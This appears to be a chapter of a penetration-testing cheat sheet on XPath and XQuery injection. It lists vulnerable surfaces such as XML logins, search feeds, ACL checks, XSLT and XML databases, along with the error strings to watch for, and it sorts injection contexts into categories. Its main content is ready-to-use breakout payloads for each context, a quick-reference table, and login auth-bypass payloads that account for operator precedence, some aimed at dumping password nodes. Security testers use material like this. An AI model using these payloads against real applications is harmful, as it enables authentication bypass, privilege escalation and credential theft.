# Injection Points & Context Classification

Every surface where user input becomes XPath, how to find it, and how to classify the
*context* your input lands in — because the breakout depends entirely on context.
Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## 1. The surfaces (where to look)

**▸ XML-backed authentication ★.** A login that validates against an XML user store.
Both `username` and `password` feed the predicate:
```
//users/user[username/text()='‹U›' and password/text()='‹P›']
```
The highest-value target — a working breakout is an auth bypass and a credential dump
(`06`). Blind indicator: login succeeds vs fails is a perfect boolean oracle.

**▸ Search / filter over an XML document or feed ★.** Catalogue, RSS/Atom, a SOAP
backend, an XML-config site. Input lands in a predicate that filters items:
```
//catalog/book[contains(title,'‹Q›')]
//article[publication_date='‹Q›']
```
In-band by nature — results render — so union-and-read works (`03` §C, `06`).

**▸ Authorization / entitlement checks.** "Can user X do Y?" resolved against an
XML ACL. Injection flips the boolean → privilege escalation / authz bypass.
```
boolean(/acl/user[@name='‹U›']/perm[text()='admin'])
```

**▸ Content / config lookup by key.** CMS/app selecting a page, product, or setting by a
user-supplied id/slug. Often numeric context (`@id=‹N›`) → `or 1=1` with no quotes.

**▸ XSLT dynamic XPath.** A stylesheet embeds a parameter in a `select`/`test`
expression. Injection into the XPath *inside* the XSLT:
```xml
<xsl:value-of select="/data/item[@id='‹INPUT›']"/>
<xsl:if test="‹INPUT›">
```
⚑ XSLT (esp. Saxon/Xalan) also exposes extension functions → can chain to file read /
Java calls; treat a reachable XSLT like a 2.0+ engine (`05`).

**▸ Native XML database query (XQuery) ★★.** eXist-db, BaseX, MarkLogic, Sedna, Zorba.
The app passes a value into a server-side XQuery. This is *XQuery* injection — FLWOR
breakout, file read, and **RCE** via engine modules (`05`). Fingerprint by probing
2.0+/XQuery functions (`01` §3).

**▸ JSON→XML / XML API bodies.** An endpoint takes JSON or XML, converts/stores it as
XML, then builds an XPath from a field. Inject into the field value. Often paired with
XXE on the same parser (`../xxe`).

**Where exactly the value sits:** URL query params, POST form fields, JSON body values,
XML element/attribute text, SOAP parameters, HTTP headers (`User-Agent`, `Referer`,
custom), cookies, and any path segment the app uses as a lookup key.

---

## 2. Finding it (detection surface)

- Proxy everything (**Burp**/Caido/ZAP). Flag any endpoint that smells XML: SOAP, RSS,
  `Content-Type: */xml`, `.xml` lookups, catalogue/search, legacy login.
- Fuzz each parameter with the metachar probes (`03` §A) and watch for XPath-shaped
  errors: `Invalid expression`, `XPathException`, `Error parsing XPath`,
  `SyntaxError: Invalid XPath`, `javax.xml.xpath`, `lxml.etree.XPathEvalError`,
  `System.Xml.XPath.XPathException`, `Unknown error in XPath`.
- A single `'` that breaks a value but `''` (two quotes) "repairs" it ⇒ string literal.
- A benign change in the *result set* (more/zero items) with no error ⇒ you're in a
  predicate and can widen it.

⚑ No error does **not** mean no injection — many stacks swallow XPath errors. Fall
through to boolean/time/OOB probes (`04`, `03` §G).

---

## 3. Classify the context (pick your breakout)

The breakout is decided by *where* your input sits in the expression. Send `'`, `"`, `]`,
`)`, and a space one at a time and read the raw behaviour.

### Context A — inside a single-quoted string literal (most common)
```
//user[name='‹HERE›']
```
Close the quote, add logic, re-balance:
```
' or '1'='1            ' or ''='            '] | //* | a['
```

### Context B — inside a double-quoted string literal
```
//user[name="‹HERE›"]
```
Use `"`:
```
" or "1"="1            " or ""="
```

### Context C — numeric / unquoted predicate
```
//user[id=‹HERE›]       //item[@price>‹HERE›]
```
No quotes needed — append boolean logic directly:
```
1 or 1=1               0 or count(//user)>0
```

### Context D — standalone step / path position
```
/data/‹HERE›            //‹HERE›/text()
```
You control a node name — inject a full step, union, or function:
```
*[position()=1]        //* | /*        user[name()='x']
```

### Context E — inside a function argument
```
contains(title,'‹HERE›')     substring(name,1,‹HERE›)
```
Close the function call and the predicate:
```
')] | //password/text() | a[contains('x','x      (break out of contains+predicate)
```

### Context F — the whole predicate / boolean (XSLT `test=`, authz)
```
<xsl:if test="‹HERE›">       boolean(‹HERE›)
```
Supply a full boolean expression — no quote-breaking needed:
```
1=1                    count(//user)>0        true()
```

### Context G — inside an XQuery FLWOR / string (native XML DB)
```
for $x in //user where $x/name='‹HERE›' return $x
```
Break out into XQuery (`05`): close the string, inject expressions, `return` your own
node set, or call an extension function.

---

## 4. Context → breakout quick table

| Context | Probe that confirms | Minimal breakout | Re-balance tail |
|---|---|---|---|
| A single-quoted | `'` errors, `''` repairs | `' or '1'='1` | `or 'a'='a` |
| B double-quoted | `"` errors | `" or "1"="1` | `or "a"="a` |
| C numeric | `1 or 1=1` widens set | `or 1=1` | `or 1=1` |
| D node name/step | `*` or `//*` changes set | `*[1]`, `//* | a` | balance `[ ]` |
| E function arg | `')` errors | `')]|//*|a[contains('x','x` | re-open the call |
| F whole boolean | `1=1` vs `1=2` differ | `1=1` / `true()` | n/a |
| G XQuery string | `'` + `}`/`)` errors | close string, inject FLWOR | re-balance braces |

⚑ Re-balancing beats truncating in XPath 1.0 — you cannot comment out the tail (no
comment syntax). Always leave the overall expression syntactically valid: finish with
`or 'a'='a` (string) or `or 1=1` (numeric) so the engine still parses it. In 2.0+/XQuery
you *can* sometimes use `(: ... :)` comments, but balance beats comments for reliability.

---

## 5. Two-parameter contexts (login) — pick the right field

When both username and password feed one predicate
(`[name='‹U›' and password='‹P›']`), you can inject in either:

- **Username field:** `' or '1'='1` → `[name='' or '1'='1' and password='x']`. ⚑ `and`
  binds tighter than `or`, so this is `[name='' or ('1'='1' and password='x')]` — still
  false unless password matches. Fix by also neutralizing the password clause:
  `admin' or '1'='1' or 'a'='a` or inject so your `or` dominates (`06` §auth).
- **Comment out the password clause** where 2.0+/XQuery allows `(:`:
  `admin'] (: ` — rarely available; prefer the balanced `or` form in `06`.

See `06` for the operator-precedence-correct auth-bypass payloads.
